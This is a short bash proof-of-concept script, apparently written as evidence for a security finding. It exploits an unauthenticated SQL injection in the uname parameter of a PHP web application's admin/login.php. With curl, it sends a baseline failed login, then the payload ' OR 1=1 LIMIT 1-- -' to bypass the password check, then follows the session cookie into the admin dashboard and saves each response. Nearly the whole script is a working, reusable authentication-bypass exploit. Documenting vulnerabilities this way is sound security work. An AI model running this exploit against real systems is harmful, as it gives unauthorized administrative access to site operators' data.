#!/usr/bin/env bash
# F1 PoC: unauthenticated SQLi -> admin auth bypass (admin/login.php, uname param)
# Captures full request/response transcripts as evidence.
set -euo pipefail
BASE=http://localhost:8080/columbans
OUT="${1:-evidence}"
mkdir -p "$OUT"
JAR="$OUT/cookies.txt"
rm -f "$JAR"

echo "[1/3] baseline: valid username + WRONG password (must fail)"
curl -s -i -c "$JAR" \
  --data-urlencode 'btnlogin=Login' \
  --data-urlencode 'uname=janobe@gmail.com' \
  --data-urlencode 'pass=wrongpass' \
  "$BASE/admin/login.php" -o "$OUT/1-baseline-wrong-password.txt"
grep -q 'Username or Password Not Registered' "$OUT/1-baseline-wrong-password.txt" \
  && echo "    -> rejected as expected (alert: Not Registered)"

echo "[2/3] attack: SQLi in uname -> OR 1=1 LIMIT 1, comment out password check"
curl -s -i -c "$JAR" \
  --data-urlencode 'btnlogin=Login' \
  --data-urlencode "uname=' OR 1=1 LIMIT 1-- -" \
  --data-urlencode 'pass=x' \
  "$BASE/admin/login.php" -o "$OUT/2-sqli-auth-bypass.txt"
grep -q 'window.location = "index.php"' "$OUT/2-sqli-auth-bypass.txt" \
  && ! grep -q 'Not Registered' "$OUT/2-sqli-auth-bypass.txt" \
  && echo "    -> login SUCCESS branch reached (redirect to index.php, no failure alert)"

echo "[3/3] follow session into the admin dashboard"
curl -s -i -b "$JAR" "$BASE/admin/index.php" -o "$OUT/3-admin-dashboard.txt"
grep -oiE 'Janno Palacios|Administrator|Logout' "$OUT/3-admin-dashboard.txt" | sort -u | sed 's/^/    marker: /'

echo "evidence written to $OUT/"
